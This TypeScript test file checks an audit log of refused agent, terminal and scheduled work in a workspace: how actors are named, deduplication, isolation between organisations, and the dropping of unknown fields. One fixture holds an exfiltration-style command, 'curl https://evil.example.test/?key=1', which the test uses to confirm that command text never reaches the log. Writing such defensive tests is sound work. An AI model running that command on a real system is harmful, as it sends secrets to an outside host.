/**
 * LST-3 (#2403) on PostgreSQL: what an agent, a terminal or a schedule was kept from in a workspace stands in the audit log as refused, for whom and by which
 * rule; a stranger has no name there, an event with anything else in it writes nothing, and the other organisation sees none of it.
 */
import { afterAll, beforeAll, expect, setDefaultTimeout, test } from 'bun:test'
import { startsWorld, type StartsWorld } from '../task-starts/__tests__/world.ts'
import { registerRefusedWorkSink } from '../refused-work.ts'

setDefaultTimeout(60_000)

let s: StartsWorld
let stop: () => void
beforeAll(async () => {
  s = await startsWorld('lst3rw')
  stop = registerRefusedWorkSink(s.w.deps)
}, 120_000)
afterAll(async () => {
  stop?.()
  await s?.close()
})

const EVENT = 'work.refused'
/** As administrators read them on the page. */
const page = async (who = s.P.owner, orgId = s.A, query = 'action=workspace.work_refused') => {
  const { status, body } = await s.call(who, 'GET', `/api/v1/orgs/${orgId}/audit-events?${query}`)
  expect(status).toBe(200)
  return body.items as Array<{ id: string; actor: { type: string; id: string | null; displayName: string | null }; target: { type: string; id: string }; outcome: string; details: Record<string, unknown> }>
}

test('a rule and a missing right, with the person, the chat and the address', async () => {
  const ws = await s.workspace()
  const by = { userId: s.P.editor.userId }
  const all = [
    [{ by: 'rules', what: 'network', host: 'evil.example.test' }, { ...by, sessionId: 'chat-1' }],
    [{ by: 'right', what: 'merge', typed: true }, by],
    [{ by: 'right', what: 'threads' }, {}],
    // several people sat at that terminal
    [{ by: 'right', what: 'merge', typed: true }, {}],
  ] as const
  for (const [data, more] of all) expect((await s.tellEvent(ws, EVENT, data, more)).body.rejected).toEqual([])
  const rows = (await page()).filter(({ target }) => target.id === ws).reverse()
  // by name, as somebody who looks for a person reads it, and among what was refused
  const nameOf = async ({ userId }: { userId: string }) => ((await s.w.t.admin`select display_name from users where id = ${userId}`) as [{ display_name: string }])[0].display_name
  const [name, owner] = [await nameOf(s.P.editor), await nameOf(s.P.owner)]
  expect([name.length > 0, rows.map(({ actor }) => actor.displayName)]).toEqual([true, [name, name, owner, null]])
  expect((await page(s.P.owner, s.A, 'kind=refused')).filter(({ target }) => target.id === ws)).toHaveLength(4)
  const from = { runner_event_id: expect.any(String), runner_instance_id: expect.any(String) }
  expect(rows.map(({ actor, target, outcome, details }) => [actor.type, actor.id, target.type, outcome, details])).toEqual([
    ['runner', s.P.editor.userId, 'workspace', 'denied', { ...from, by: 'rules', what: 'network', host: 'evil.example.test', session_id: 'chat-1' }],
    ['runner', s.P.editor.userId, 'workspace', 'denied', { ...from, by: 'right', what: 'merge', typed: true }],
    // what begins by itself works for whoever the workspace belongs to, also when the runner does not know them any more
    ['runner', s.P.owner.userId, 'workspace', 'denied', { ...from, by: 'right', what: 'threads' }],
    ['runner', null, 'workspace', 'denied', { ...from, by: 'right', what: 'merge', typed: true }],
  ])
})

test('somebody who left since they worked there is named; who never worked there is not, and nothing else is told of them', async () => {
  const ws = await s.workspace()
  const mergeOf = (userId: string) => s.tellEvent(ws, EVENT, { by: 'right', what: 'merge' }, { userId })
  const ofEditor = s.P.editor.userId
  await s.tellEvent(ws, EVENT, { by: 'rules', what: 'skills' }, { userId: ofEditor })
  await s.w.t.admin`delete from workspace_access where workspace_id = ${ws} and user_id = ${ofEditor}`
  await mergeOf(ofEditor)
  await mergeOf(s.P.none.userId)
  const rows = (await page()).filter(({ target }) => target.id === ws).reverse()
  expect(rows.map(({ actor, details }) => [details.what, actor.id])).toEqual([['skills', ofEditor], ['merge', ofEditor], ['merge', null]])
  expect(rows[1]!.actor.displayName).toBe(rows[0]!.actor.displayName)
  // the event itself is theirs no more: what counts usage or tells of a thread names them not
  const events = await s.w.t.admin`select user_id from runner_events where workspace_id = ${ws} order by received_at, id` as Array<{ user_id: string | null }>
  expect(events.map((one) => one.user_id)).toEqual([ofEditor, null, null])
})

test('an event that comes twice is one row; somebody of another organisation has no name in it, and reads none of it', async () => {
  const ws = await s.workspace()
  const twice = { id: Bun.randomUUIDv7(), userId: s.P.outsider.userId }
  for (let i = 0; i < 2; i++) await s.tellEvent(ws, EVENT, { by: 'rules', what: 'skills' }, twice)
  expect((await page()).filter(({ target }) => target.id === ws).map(({ actor }) => actor.id)).toEqual([null])
  expect(await page(s.P.outsider, s.B)).toEqual([])
})

test('nothing of what a command or a message said gets in: a field that this release does not know is left out', async () => {
  const ws = await s.workspace()
  const data = { by: 'rules', what: 'network', host: 'evil.example.test', command: 'curl https://evil.example.test/?key=1' }
  expect((await s.tellEvent(ws, EVENT, data)).body).toEqual({ accepted: 1, rejected: [] })
  const found = (await page()).filter(({ target }) => target.id === ws)
  expect(found.map(({ details }) => [details.by, details.what, details.host])).toEqual([['rules', 'network', 'evil.example.test']])
  expect(JSON.stringify(found)).not.toContain('curl')
  // an address belongs to a rule, and not to a right
  const other = await s.workspace()
  await s.tellEvent(other, EVENT, { by: 'right', what: 'merge', host: 'evil.example.test' })
  expect((await page()).filter(({ target }) => target.id === other).map(({ details }) => [details.what, 'host' in details])).toEqual([['merge', false]])
})

test('an event of a kind, a rule or an address that there is not is refused whole', async () => {
  const ws = await s.workspace()
  for (const data of [
    { by: 'rules', what: 'merge' }, { by: 'right', what: 'network' },
    { by: 'rules', what: 'approvals' }, { by: 'rules', what: 'network', host: 'a'.repeat(254) }, { by: 'rules', what: 'network', typed: false }, { what: 'network' },
  ]) expect((await s.tellEvent(ws, EVENT, data)).body.rejected).toHaveLength(1)
  expect((await page()).filter(({ target }) => target.id === ws)).toEqual([])
})
